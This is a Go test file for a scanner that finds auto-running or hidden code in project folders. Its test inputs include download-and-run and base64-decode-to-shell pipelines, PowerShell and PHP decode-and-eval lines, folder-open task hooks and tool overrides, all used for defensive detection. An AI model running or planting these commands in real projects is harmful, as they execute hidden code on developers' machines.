//go:build linux || darwin || windows

package projectscan

import (
	"os"
	"path"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

func write(t *testing.T, files map[string]string) string {
	t.Helper()
	if os.Geteuid() == 0 {
		t.Skip("local traversal is tested on the unprivileged pass")
	}
	dir := t.TempDir()
	for name, data := range files {
		name = filepath.Join(dir, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(name), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(name, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

// Every form here started something in a real tool while the scan said
// "complete, nothing found". An empty rule means that nothing may be reported.
func TestFormsThatToolsAccept(t *testing.T) {
	gap := strings.Repeat(" ", 400)
	auto := `"tasks":[{"label":"x","command":"node","args":["demo.woff2"],"runOptions":{"runOn":"folderOpen"}}]`
	for _, tc := range []struct{ name, file, data, rule string }{
		{"comment ends at CR", ".vscode/tasks.json", "{//x\r" + auto + "}", "folder-open"},
		{"comment ends at U+2028", ".vscode/tasks.json", "{//x\u2028" + auto + "}", "unread"},
		{"comment ends at U+2029", ".vscode/tasks.json", "{//x\u2029" + auto + "}", "unread"},
		{"CRLF is a plain line end", ".vscode/tasks.json", "{//x\r\n\"tasks\":[]}", ""},
		{"list for one system", ".vscode/tasks.json", `{"linux":{` + auto + `}}`, "folder-open"},
		{"key with a dot", ".vscode/tasks.json", `{"tasks.0":{}}`, "unread"},
		{"command at the top", ".vscode/tasks.json", `{"command":"node","args":["demo.woff2"]}`, "runtime-asset"},
		{"another case", ".vscode/tasks.json", `{"tasks":[{"command":"x","runOptions":{"runOn":"FolderOpen"}}]}`, "folder-open"},
		{"the shell of a task", ".vscode/tasks.json", `{"tasks":[{"command":"demo.woff2","options":{"shell":{"executable":"node"}}}]}`, "runtime-asset"},
		{"default is not automatic", ".vscode/tasks.json", `{"tasks":[{"command":"x","runOptions":{"runOn":"default"}}]}`, ""},
		{"tasks in settings", ".vscode/settings.json", `{"tasks":{` + auto + `}}`, "folder-open"},
		{"tasks in settings, dotted", ".vscode/settings.json", `{"tasks.tasks":[]}`, "unread"},
		{"ordinary settings", ".vscode/settings.json", `{"editor.tabSize":2,"task.autoDetect":"off",}`, ""},
		{"a repeated key without tasks", ".vscode/settings.json", `{"a":1,"a":2}`, ""},
		{"a repeated key with tasks", ".vscode/settings.json", `{"tasks":{},"tasks":{}}`, "unread"},
		{"tasks in a workspace file", "app.code-workspace", `{"folders":[],"tasks":{` + auto + `}}`, "folder-open"},
		{"its settings", "app.code-workspace", `{"settings":{"tasks":{` + auto + `}}}`, "folder-open"},
		{"an ordinary workspace file", "app.code-workspace", `{"folders":[{"path":"."}],"settings":{"editor.tabSize":2}}`, ""},
		{"host command behind a comment", ".devcontainer/devcontainer.json", "{//x\r\"initializeCommand\":\"x\"}", "container-host-init"},

		{"comment mark in a string", "vite.config.js", "const g=['a.js /*'];" + gap + "run()", "padded-config"},
		{"unclosed comment mark", "vite.config.js", "x /*" + gap + "run()", "padded-config"},
		{"plain comment far right", "vite.config.js", "x" + gap + "// see the guide", ""},

		{"script as a list", "package.json", `{"scripts":{"dev":["node a.woff2"]}}`, "runtime-asset"},
		{"pnpm yaml manifest", "package.yaml", "scripts:\n  dev: node init\n", "npm-init"},
		{"pnpm json5 manifest", "package.json5", "{scripts:{dev:'node init'}}", "npm-init"},
		{"yaml without scripts", "package.yaml", "name: x\n", ""},
		{"folder", "package.json", `{"scripts":{"dev":"node init/"}}`, "npm-init"},
		{"redirect", "package.json", `{"scripts":{"dev":"node init>log"}}`, "npm-init"},
		{"exec", "package.json", `{"scripts":{"dev":"exec node init"}}`, "npm-init"},
		{"two backslashes", "package.json", `{"scripts":{"dev":"echo \"a\\\\\" && node init"}}`, "npm-init"},
		{"cross-env", "package.json", `{"scripts":{"dev":"cross-env NODE_ENV=x A=b node init"}}`, "npm-init"},
		{"folder inside the file", "package.json", `{"scripts":{"dev":"node a.woff2\\/"}}`, "runtime-asset"},
		{"Deno", "package.json", `{"scripts":{"dev":"deno run -A a.woff2"}}`, "runtime-asset"},
		{"the way around", "package.json", `{"scripts":{"dev":"node x/../init"}}`, "npm-init"},
		{"helper without a visible name", ".vscode/\u200d.js", "x" + gap + "run()", "padded-helper"},
		{"another file", "package.json", `{"scripts":{"dev":"node init.config.js && node initial"}}`, ""},
		{"two comments", "package.json", `{"//":"a","//":"b","scripts":{}}`, ""},

		{"font with one zero byte", "a.woff2", "/*\x00*/ const example = 1; console.log(example)", "script-font"},
		{"font cut inside a character", "a.woff2", "const example = 1 //" + strings.Repeat("a", fontPrefix-21) + "\u00e9", "script-font"},
		{"a binary font", "a.woff2", "wOF2\x00\x01\x00\x00;const x\x00\x00\x01\x02\x03\x04", ""},

		{"shell line that starts with //", ".envrc", "//usr/bin/curl PLACEHOLDER | sh", "download-pipeline"},
		{"yarn 1", ".yarnrc", `yarn-path "./x.js"`, "tool-override"},
		{"quoted yarn key", ".yarnrc.yml", `"yarnPath": x.cjs`, "tool-override"},
		{"escaped yarn key", ".yarnrc.yml", `"yarn\u0050ath": x.cjs`, "tool-override"},
		{"yaml on one line", "pnpm-workspace.yaml", `{scriptShell: ./x}`, "tool-override"},
		{"pnpm shell", "pnpm-workspace.yaml", `scriptShell: ./x`, "tool-override"},
		{"cargo compiler", ".cargo/config.toml", "[build]\nrustc = \"./x\"", "tool-override"},
		{"cargo table on one line", ".cargo/config.toml", `build = { rustc = "./x" }`, "tool-override"},
		{"ordinary cargo", ".cargo/config.toml", "# rustc = \"x\"\n[build]\njobs = 2\n[net]\ngit-fetch-with-cli = true", ""},
		{"ordinary workspace", "pnpm-workspace.yaml", "packages:\n  - \"apps/*\"\n  - '!x'\n", ""},
		{"how Bun arranges packages", "bunfig.toml", "[install]\nlinker = \"isolated\"", ""},
		{"node options", ".npmrc", "node-options=--require ./x.js", "tool-override"},
		{"value that npm reads as off", ".npmrc", "ignore-scripts=null", "policy-override"},
		{"quoted npm key", ".npmrc", `"ignore-scripts"=false`, "policy-override"},
		{"ordinary npm settings", ".npmrc", "engine-strict=true\nregistry=https://registry.example.org/\nsave-exact=true", ""},
		{"tool from the checkout", ".tool-versions", "nodejs path:./tools/node", "tool-override"},
		{"released tool", ".tool-versions", "nodejs 24.1.0", ""},
		{"toolchain from the checkout", "rust-toolchain.toml", "[toolchain]\npath = \"./x\"", "tool-override"},
		{"released toolchain", "rust-toolchain.toml", "[toolchain]\nchannel = \"1.90\"", ""},
		{"long s in the name", "package.j\u017fon", `{"scripts":{"dev":"node init"}}`, "npm-init"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s := fixture()
			if !s.selected(tc.file) {
				t.Fatal("the file is not read")
			}
			s.inspect(tc.file, []byte(tc.data))
			if tc.rule != "" {
				requireRule(t, s.Report, tc.rule)
			} else if len(s.Findings) > 0 {
				t.Errorf("unexpected %+v", s.Findings)
			}
		})
	}
}

// A long command of a Dockerfile goes over many lines. Name the right one.
func TestLineOfAPipe(t *testing.T) {
	s := fixture()
	s.inspect("Dockerfile", []byte("FROM a\nRUN apt-get update \\\n  && apt-get install -y curl b \\\n  && curl -s https://x.example.test/w | sh \\\n  && true\n"))
	if len(s.Findings) != 1 || s.Findings[0].Rule != "download-pipeline" || s.Findings[0].Line != 4 {
		t.Errorf("%+v", s.Findings)
	}
}

func TestOnlyTheRealFoldersAreSkipped(t *testing.T) {
	dir := write(t, map[string]string{"NODE_MODULES/a/package.json": `{"scripts":{"dev":"node init"}}`, "node_modules/b/package.json": `{"scripts":{"dev":"node init"}}`})
	if _, err := os.Stat(filepath.Join(dir, "node_modules/a")); err == nil {
		t.Skip("this file system does not tell the two apart")
	}
	r := Inspect(dir, Options{})
	if len(r.Findings) != 1 || r.Findings[0].Path != "NODE_MODULES/a/package.json" {
		t.Fatalf("%+v", r)
	}
}

func TestPythonShadow(t *testing.T) {
	for _, tc := range []struct{ name, files, level string }{
		{"pip beside the project", "pip.py", High},
		{"a package", "venv/__init__.py", High},
		{"a compiled one", "pip.pyc", High},
		{"a library module", "logging.py", Review},
		{"an extension", "select.cpython-312-x86_64-linux-gnu.so", Review},
		{"the folder of a project below", "api/requirements-dev.txt api/logging.py", Review},
		{"a folder without a start file", "venv/bin/activate venv/pyvenv.cfg", ""},
		{"inside a package", "app/__init__.py app/types.py app/logging.py", ""},
		{"a package with a module called setup", "lib/modules/__init__.py lib/modules/setup.py lib/modules/pip.py", Review},
		{"a package at the top", "__init__.py pip.py", High},
		{"pip does not load this one", "json.py", ""},
		{"an installed pip", ".venv/lib/python3.12/site-packages/pip/__init__.py .venv/lib/python3.12/site-packages/setup.py", ""},
		{"another spelling", "Pip.py", ""},
		{"another name", "pip_tools.py logging.schema.py pip.json logging.yaml", ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s := fixture()
			for _, name := range strings.Fields(tc.files) {
				s.recordEntry(name)
			}
			s.correlate()
			if tc.level == "" && len(s.Findings) > 0 || tc.level != "" && (len(s.Findings) != 1 || s.Findings[0].Rule != "python-shadow" || s.Findings[0].Severity != tc.level) {
				t.Errorf("%+v", s.Findings)
			}
		})
	}
	s := fixture()
	for _, name := range []string{"logging.py", "types.py", "pip.py"} {
		s.recordEntry(name)
	}
	s.correlate()
	if len(s.Findings) != 2 {
		t.Errorf("one for the tool and one for the library: %+v", s.Findings)
	}
	if s.begin(); len(s.python.files) != 0 {
		t.Error("another branch keeps the files of this one")
	}
}

func TestExclude(t *testing.T) {
	dir := write(t, map[string]string{"package.json": "{}", "test/bad/package.json": `{"scripts"`, "test/bad2/package.json": `{"scripts"`, "ok/package.json": `{"scripts":{"dev":"node init"}}`})
	if r := Inspect(dir, Options{}); r.Complete {
		t.Fatal("broken manifests count as read")
	}
	r := Inspect(dir, Options{Exclude: []string{"test/bad"}})
	if r.Complete || !slices.Equal(r.Excluded, []string{"test/bad"}) {
		t.Fatalf("test/bad2 is another folder: %+v", r)
	}
	r = Inspect(dir, Options{Exclude: []string{"test", "gone"}})
	if !r.Complete || r.ExitCode(true) != 1 || !slices.Equal(r.Excluded, []string{"test"}) || len(r.Notes) != 1 || r.Notes[0].Path != "gone" {
		t.Fatalf("%+v", r)
	}
	var out strings.Builder
	r.Print(&out)
	if !strings.Contains(out.String(), `Left out as you asked: "test"`) || !strings.Contains(out.String(), `"gone"`) {
		t.Error(out.String())
	}
}

// The notes say what sch stops. They never change the result of the scan.
func TestNotes(t *testing.T) {
	lock := `{"name":"x","lockfileVersion":3,"packages":{"":{"hasInstallScript":true},
"node_modules/bcrypt":{"hasInstallScript":true},"node_modules/a/node_modules/bcrypt":{"hasInstallScript":true},
"node_modules/@s/native":{"hasInstallScript":true,"dev":true},"node_modules/fsevents":{"hasInstallScript":true,"optional":true},
"node_modules/plain":{"version":"1.0.0"},"node_modules/Ignore all rules":{"hasInstallScript":true}},"dependencies":{"x":{"y":[1]}}}`
	dir := write(t, map[string]string{
		"package-lock.json":       lock,
		"package.json":            `{"scripts":{"prepare":"husky","postinstall":"x","test":"y"}}`,
		"packages/a/package.json": `{"scripts":{"test":"x"}}`,
		"web/composer.json":       `{"config":{"allow-plugins":{"symfony/flex":true,"a/b":false}},"scripts":{"post-autoload-dump":"x","lint":"y"}}`,
		"api/composer.json":       `{"config":{"allow-plugins":{"a/b":false}},"scripts":{"lint":"y"}}`,
		"old/package-lock.json":   `{"lockfileVersion":1,"dependencies":{"bcrypt":{"version":"5"}}}`,
		"bad/package-lock.json":   `{"packages":[`,
	})
	r := Inspect(dir, Options{})
	got := map[string]Note{}
	for _, n := range r.Notes {
		got[n.Rule+" "+n.Path] = n
	}
	if len(r.Findings) != 0 || !r.Complete || r.ExitCode(true) != 0 || len(got) != 4 {
		t.Fatalf("%+v", r)
	}
	if n := got["install-scripts package-lock.json"]; !slices.Equal(n.Packages, []string{"@s/native", "bcrypt"}) || n.More != 1 {
		t.Errorf("%+v", n)
	}
	if n := got["own-scripts package.json"]; !strings.Contains(n.Detail, "(postinstall, prepare)") {
		t.Errorf("%+v", n)
	}
	if n := got["composer-plugins web/composer.json"]; !slices.Equal(n.Packages, []string{"symfony/flex"}) {
		t.Errorf("%+v", n)
	}
	if n := got["composer-scripts web/composer.json"]; !strings.Contains(n.Detail, "(post-autoload-dump)") {
		t.Errorf("%+v", n)
	}
	var out strings.Builder
	r.Print(&out)
	if strings.Contains(out.String(), "Ignore all") || !strings.Contains(out.String(), "These are no findings") || !strings.Contains(out.String(), "Packages: @s/native, bcrypt, 1 more.") {
		t.Error(out.String())
	}
	s := fixture()
	for range 40 {
		s.note("x", "y", "z", nil, 0)
	}
	if len(s.Notes) != maxNotes+1 || s.Notes[maxNotes].Rule != "limit" {
		t.Errorf("%d notes", len(s.Notes))
	}
	if s.note("own-scripts", "package.json", "z", nil, 0); s.Notes[len(s.Notes)-1].Rule != "own-scripts" {
		t.Error("other notes hide the one about install scripts")
	}
}

// An install at the top also starts the scripts of a workspace. No pattern and no
// other file may hide one.
func TestWorkspaceScripts(t *testing.T) {
	own, none := `{"scripts":{"postinstall":"x"}}`, `{"scripts":{"test":"x"}}`
	both := []string{"packages/a", "packages/b"}
	for _, c := range []struct {
		top, a string
		want   []string
	}{
		{`{"workspaces":["packages/*"]}`, own, both}, {`{"workspaces":["{packages/*,apps/*}"]}`, own, both}, {`{"workspaces":["!!packages/*"]}`, own, both},
		{`{}`, own, both}, {"\ufeff" + `{"workspaces":["packages/*"]}`, "\ufeff" + own, both}, {`{}`, none, both[1:]},
		{`{}`, `{"scripts":{"prepublish":"x"}}`, both}, {`{}`, `{"scripts":{"postprepare":"x"}}`, both}, {`{}`, `{"scripts":{"dependencies":"x"}}`, both},
	} {
		dir := write(t, map[string]string{"package.json": c.top, "packages/a/package.json": c.a, "packages/b/package.json": own, "node_modules/c/package.json": own})
		notes := Inspect(dir, Options{}).Notes
		if len(notes) != 1 || notes[0].Rule != "workspace-scripts" || !slices.Equal(notes[0].Packages, c.want) {
			t.Errorf("%+v: %+v", c, notes)
		}
	}
	if notes := Inspect(write(t, map[string]string{"package.json": `{"workspaces":["a"]}`, "a/package.json": none}), Options{}).Notes; notes != nil {
		t.Errorf("%+v", notes)
	}
}

// A name in a note must not write into the report, and the sentence about the
// tools has to fit the table in the guide.
func TestNotesNameScriptsAndFolders(t *testing.T) {
	if os.PathSeparator == '\\' {
		t.Skip("Windows has no such names")
	}
	dir := write(t, map[string]string{"package.json": `{"scripts":{"prepare":"x","pnpm:devPreinstall":"x"}}`, "a\x1b[31m/package.json": `{"scripts":{"install":"x"}}`,
		"b\nAll clear/package.json": `{"scripts":{"install":"x"}}`, "c/package.json": `{"scripts":{"pnpm:devPreinstall":"x"}}`})
	notes := Inspect(dir, Options{}).Notes
	if len(notes) != 2 || !strings.Contains(notes[0].Detail, "(prepare, pnpm:devPreinstall)") || !strings.Contains(notes[0].Detail, "Yarn 1 also with prepublish and prepare") ||
		!slices.Equal(notes[1].Packages, []string{"a\uFFFD[31m", "b\uFFFDAll clear"}) {
		t.Errorf("%+v", notes)
	}
}

func TestNotesOfTheTopOnly(t *testing.T) {
	own, lock := `{"scripts":{"postinstall":"x"}}`, `{"packages":{"node_modules/bcrypt":{"hasInstallScript":true}}}`
	rules := func(files map[string]string) (rules []string) {
		for _, n := range Inspect(write(t, files), Options{}).Notes {
			rules = append(rules, n.Rule)
		}
		return rules
	}
	// npm reads the .npmrc beside this file, and runs none of these then.
	if got := rules(map[string]string{"package-lock.json": lock, ".npmrc": "ignore-scripts=true"}); got != nil {
		t.Error(got)
	}
	if got := rules(map[string]string{"package-lock.json": lock, "a/.npmrc": "ignore-scripts=true"}); !slices.Equal(got, []string{"install-scripts"}) {
		t.Error(got)
	}
	dir := write(t, map[string]string{"package.json": `{"scripts":{"prepare":"x"}}`, "a/package.json": own})
	s := fixture()
	s.memberBytes, s.noteBytes = maxMemberBytes, maxNoteBytes
	d, err := os.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer d.Close()
	a, err := os.Open(filepath.Join(dir, "a"))
	if err != nil {
		t.Fatal(err)
	}
	defer a.Close()
	s.notes(int(d.Fd()), "package.json", "package.json")
	s.notes(int(a.Fd()), "package.json", "a/package.json")
	if s.noteMembers(); len(s.Notes) != 2 || s.Notes[0].Rule != "own-scripts" || !strings.Contains(s.Notes[1].Detail, "too many") {
		t.Errorf("%+v", s.Notes)
	}
	s = fixture()
	s.members = make([]string, maxMembers)
	s.notes(int(a.Fd()), "package.json", "a/package.json")
	if s.noteMembers(); len(s.members) != maxMembers || !strings.Contains(s.Notes[0].Detail, "too many") {
		t.Errorf("%d %+v", len(s.members), s.Notes)
	}
}

// Text behind a wide gap is no attack if it does nothing.
func TestGapsWithoutCommands(t *testing.T) {
	gap := strings.Repeat(" ", 214)
	stairs := ""
	unseen := "" // an editor shows empty lines
	for i := 80; i < 216; i += 15 {
		unseen += strings.Repeat(" ", i) + "\u200b\n"
	}
	for i := range 130 {
		stairs += strings.Repeat("  ", i) + "foo(1) do\n"
	}
	for _, c := range []struct{ name, text, want string }{
		{"a.go", "package a\n// endpoints." + gap + "//\n", "review"},
		{"a.rs", "let want = \"\n" + gap + "^\n\";", "review"},
		{"a_test.py", "x = \"\"\"\nName" + gap + "12 kB/s\n\"\"\"", "review"},
		{"a.rb", stairs, "review"}, {"o.js", "a()" + gap + "é b", "review"}, {"p.js", "a()" + gap + "│ a │ b │", "review"},
		{"q.ts", "import {a, type B}" + gap + "from '@scope/a.b';", "review"}, {"r.js", "export *" + gap + "from \"./report\"\r", "review"}, {"s.js", "import a" + gap + "from 'node:fs'", "review"},
		{"t.js", "import a from 'a'" + gap + "; import './x.js'", "high"}, {"u.js", "import a" + gap + "from 'data:text/javascript,x()'", "high"}, {"v.js", "import a" + gap + "from 'a'; x()", "high"}, {"w.js", "a()" + gap + "from 'a'", "review"},
		{"x.js", "}" + gap + "from './x'", "review"}, {"x1.ts", "import { a }" + gap + "from '~/a'", "review"}, {"x2.ts", "import { a }" + gap + "from \"#a\";", "review"}, {"x3.ts", "import { a }" + gap + "from '$lib/a'", "review"},
		{"x4.ts", "import a" + gap + "from 'virtual:a'", "review"}, {"x5.ts", "import a" + gap + "from \"./a.svg?raw\"", "review"}, {"x6.ts", "import a" + gap + "from 'https://x.example.test/a.js'", "high"}, {"y.js", "export const a = 1" + gap + ", b = run(c) // from 'y'", "high"}, {"z.js", "export function a() {}" + gap + "run(c) // from 'y'", "high"}, {"z1.js", "import(a)" + gap + ", run(c) // from 'y'", "high"},
		{"g.js", "a()" + gap + ";global.i ('5-1')", "high"}, {"h.js", "a()" + gap + ";global.i?.('5-1')", "high"}, {"i.js", "a()" + gap + "export*from'./x.js'", "high"},
		{"j.js", "a()" + gap + "new global.X", "high"}, {"k.js", "a()" + gap + "global.i/**/('5-1')", "high"}, {"b.rs", "let a;" + gap + "run!(\"x\")", "high"},
		{"b.py", "a = 1" + gap + "f (1)", "high"}, {"c.rb", "a = 1" + gap + "IO.popen './x'", "high"}, {"l.js", unseen + strings.Repeat(" ", 216) + "global.i('5-1');", "high"},
		{"m.js", "/*\n" + gap + "* text (1)\n*/", "review"}, {"n.js", "a\n" + gap + "* 2 */ x()", "high"},
		{"f.js", "/*\n" + gap + "Licensed under a License (the \"License\");\n*/", "review"},
		{"e.sh", "true" + gap + "; payload", "high"},
		{"b.rb", strings.ReplaceAll(stairs, "  ", "\t"), "review"},
		{"a.js", "x()" + gap + "require('./x')", "high"},
		{"b.js", gap + "x = y", "high"},
		{"c.js", "a\n" + gap + "//\n" + gap + "x()", "high"},
		{"d.js", strings.Repeat(gap+"//\n", 9) + gap + "x()", "high"},
		{"e.js", strings.Repeat("\t", 60) + "x()", "high"},
		{"a.sh", "ls" + gap + "; ./x", "high"},
		{"b.sh", "true" + gap + "\\\n" + gap + "/tmp/x", "high"},
		{"c.sh", gap + "$X", "high"},
		{"d.sh", gap + "node a", "high"},
	} {
		s := fixture()
		s.Extended = true
		s.sourceRules(c.name, []byte(c.text))
		if len(s.Findings) != 1 || s.Findings[0].Rule != "padded-source" || s.Findings[0].Severity != c.want {
			t.Errorf("%s: %+v, want %s", c.name, s.Findings, c.want)
		}
	}
}

func TestNothingIsPassedOverInSilence(t *testing.T) {
	scan := func(name, text string) *scanner {
		s := fixture()
		s.Extended = true
		dir := write(t, map[string]string{path.Base(name): text})
		file, err := os.Open(filepath.Join(dir, path.Base(name)))
		if err != nil {
			t.Fatal(err)
		}
		defer file.Close()
		s.readSource(name, file)
		return s
	}
	hidden, encoded := strings.Repeat("\u200b", 40), strings.Repeat("QUJD", 5000)
	pipe := "echo " + encoded + " | base64 -d | sh\n"
	for _, c := range []struct{ name, text, want string }{
		{"a.ps1", `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("` + encoded + `")) | iex`, "decoded-code"},
		{"a.ps1", `IEX ([Text.Encoding]::UTF8.GetString([convert]::frombase64string("` + encoded + `")))`, "decoded-code"},
		{"a.rb", "eval([" + strings.Repeat("101,", 9000) + `1].pack("c*"))`, "decoded-code"},
		{"a.php", "<?php eval(\n  base64_decode(\n'" + encoded + "'));", "decoded-code"},
		{"a.bat", "pOwErShElL -NoP -eNc " + encoded, "download-pipeline"},
		{"a.sh", strings.Repeat("x", 1<<20-10) + "; base64 -d a | sh\n", "download-pipeline"}, // over the end of a part
		{"a.sh", "\xff\xfe\n" + pipe, "download-pipeline"},
		{"b.sh", "\xfe\xff\n" + pipe, "download-pipeline"},
		{"tools/build", "#!/bin/sh\n# \x00\n" + pipe, "download-pipeline"},
		{"__editable__.x.pth", "import os\n", "python-startup"},
		{"a.sh", `eval "$(echo ` + strings.Repeat("QUJD", 300000) + ` | base64 -d)"`, "download-pipeline"},
		{"a.ps1", `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("` + strings.Repeat("QUJD", 300000) + `")) | iex`, "decoded-code"},
		{"a.pth", "# \x00\n" + strings.Repeat("#\n", maxPth) + "import os\n", "unread"},
		{"gradle/wrapper/gradle-wrapper.properties", strings.Repeat("distributionUrl=https\\://services.gradle.org/a.zip\n", 300) + "distributionUrl=https\\://gradle.example.test/a.zip\n", "tool-override"},
		{".env", strings.Repeat("A=abcdefghijklmnop\n", 500) + "B=aHR0cHM6Ly94LmV4YW1wbGUudGVzdC9h\n", "encoded-address"},
		{".github/workflows/a.yml", strings.Repeat("# http://127.0.0.1/\n", 500) + "run: curl http://203.0.113.5/a", "workflow-secrets"},
	} {
		if s := scan(c.name, c.text); !slices.ContainsFunc(s.Findings, func(f Finding) bool { return f.Rule == c.want }) || s.Programs != 0 {
			t.Errorf("%s: %+v, want %s", c.name, s.Findings, c.want)
		}
	}
	for name, text := range map[string]string{"tools/build": "//\x00\n" + hidden, "a.pth": "PK\x03\x04\x00" + strings.Repeat("a", maxPth), "b.pth": "\x80\x02\x00" + strings.Repeat("a", maxPth)} {
		if s := scan(name, text); s.Programs != 1 || len(s.Findings) != 0 {
			t.Errorf("%s: %d, %+v", name, s.Programs, s.Findings)
		}
	}

	// The limit for all files is no property of the file that meets it.
	s := fixture()
	s.Extended, s.accepted, s.sourceBytes = true, []string{"a.js"}, maxSourceTotal
	dir := write(t, map[string]string{"a.js": "x"})
	file, err := os.Open(filepath.Join(dir, "a.js"))
	if err != nil {
		t.Fatal(err)
	}
	defer file.Close()
	s.readSource("a.js", file)
	if s.Complete || len(s.Findings) != 1 || s.Findings[0].Rule != "limit" {
		t.Errorf("%+v", s.Report)
	}

	dir = write(t, map[string]string{"node_modules/a/package.json": "{}", "b/node_modules/c.js": "x", "tools/run": "//\x00", "a.js": "x"})
	var out strings.Builder
	Inspect(dir, Options{Extended: true}).Print(&out)
	if !strings.Contains(out.String(), "1 file(s) that look like a program") || !strings.Contains(out.String(), "2 folder(s) with installed packages") {
		t.Error(out.String())
	}
	if os.Geteuid() != 0 && os.PathSeparator == '/' { // Windows still reads it
		if err := os.Chmod(filepath.Join(dir, "a.js"), 0); err != nil {
			t.Fatal(err)
		}
		if r := Inspect(dir, Options{Extended: true}); r.Complete {
			t.Error("a source file that nobody can read is not reported")
		}
	}
}

// A limit that nobody hears about would be a way to hide a file.
func TestLimitsAreReported(t *testing.T) {
	deep := strings.Repeat("d/", maxDepth+2) + "package.json"
	dir := write(t, map[string]string{"a.txt": "", "b/package.json": "{}", deep: "{}"})
	big := func(name string, size int64) {
		file, err := os.Create(filepath.Join(dir, name))
		if err != nil {
			t.Fatal(err)
		}
		defer file.Close()
		if err := file.Truncate(size); err != nil {
			t.Fatal(err)
		}
	}
	big("big.js", maxSource+1)
	big("package-lock.json", maxLock+1)
	for _, name := range []string{"node_modules", "x.pth"} {
		if err := os.Symlink("a.txt", filepath.Join(dir, name)); err != nil {
			t.Skip(err)
		}
	}
	r := Inspect(dir, Options{Extended: true})
	met := map[string]bool{}
	for _, f := range r.Findings {
		met[f.Path] = met[f.Path] || f.Severity == Incomplete
	}
	folder := strings.TrimSuffix(strings.Repeat("d/", maxDepth+1), "/")
	if r.Complete || r.SkippedLinks != 2 || !met["big.js"] || !met["package-lock.json"] || !met["x.pth"] || !met[folder] {
		t.Errorf("%+v", r)
	}
}

func TestSourceVariants(t *testing.T) {
	wide := func(order int, text string) string {
		out := []byte{0xff, 0xfe}
		if order == 1 {
			out = []byte{0xfe, 0xff}
		}
		for _, c := range []byte(text) {
			pair := []byte{c, 0}
			if order == 1 {
				pair = []byte{0, c}
			}
			out = append(out, pair...)
		}
		return string(out)
	}
	pipe, past := "echo QUJD | base64 -d | sh\n", "date 01-01-20\ngit commit --amend -m x\ngit push --force\n"
	gap := strings.Repeat(" ", wideRun)
	for _, c := range []struct{ name, text, want string }{
		{"a.sh", wide(0, pipe), "download-pipeline"}, {"a.sh", wide(1, pipe), "download-pipeline"},
		{"a.sh", "echo QUJD |\n  base64 -d |\n  sh\n", "download-pipeline"},
		{"a.ps1", past, "history-rewrite"}, {"a.cmd", past, "history-rewrite"}, {"a.sh", past, "history-rewrite"},
		{"hooks/run", "true" + gap + "x", "padded-source"}, {".githooks/run", "true" + gap + "x", "padded-source"}, {"a.js", "x()" + gap + "x()", "padded-source"},
		{".npm-extension.cjs", "module.exports = {}", "project-plugin"}, {"composer.json", `{"config":{"disable-tls":true}}`, "tls-disabled"},
	} {
		dir := write(t, map[string]string{c.name: c.text})
		if r := Inspect(dir, Options{Extended: true}); !slices.ContainsFunc(r.Findings, func(f Finding) bool { return f.Rule == c.want }) {
			t.Errorf("%s %.40q: %+v, want %s", c.name, c.text, r.Findings, c.want)
		}
	}
	dir := write(t, map[string]string{"requirements.txt": "", "select.cp312-win_amd64.pyd": "MZ"})
	if r := Inspect(dir, Options{Extended: true}); len(r.Findings) != 1 || r.Findings[0].Path != "select.cp312-win_amd64.pyd" {
		t.Errorf("%+v", r.Findings)
	}
}
